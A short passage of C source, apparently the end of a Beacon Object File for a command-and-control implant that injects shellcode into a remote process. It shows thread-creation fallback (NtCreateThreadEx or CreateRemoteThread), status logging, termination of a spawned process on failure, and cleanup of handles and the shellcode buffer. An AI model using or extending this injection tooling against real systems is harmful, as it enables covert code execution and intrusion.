            used = wantNt ? "ntcreatethreadex" : "createremotethread";
        } else {
            BeaconPrintf(0, "[shellcode] thread create fail gle=%lu (preferred=%s)\n", GetLastError(), tech);
        }
    }

    if (ok)
        BeaconPrintf(0, "[shellcode] OK tech=%s map=%s pid=%lu scSpan=%uB blockdll=%d\n", used, usedSection ? "section" : "va", pid, scSpan, blockDll);
    else if (isSpawn)
        TerminateProcess(hProc, 1);

cleanup_proc:
    if (hMainThread) CloseHandle(hMainThread);
    if (hProc) CloseHandle(hProc);
out_sc:
    if (sc) { SecureZeroMemory(sc, scLen); VirtualFree(sc, 0, MEM_RELEASE); }
}
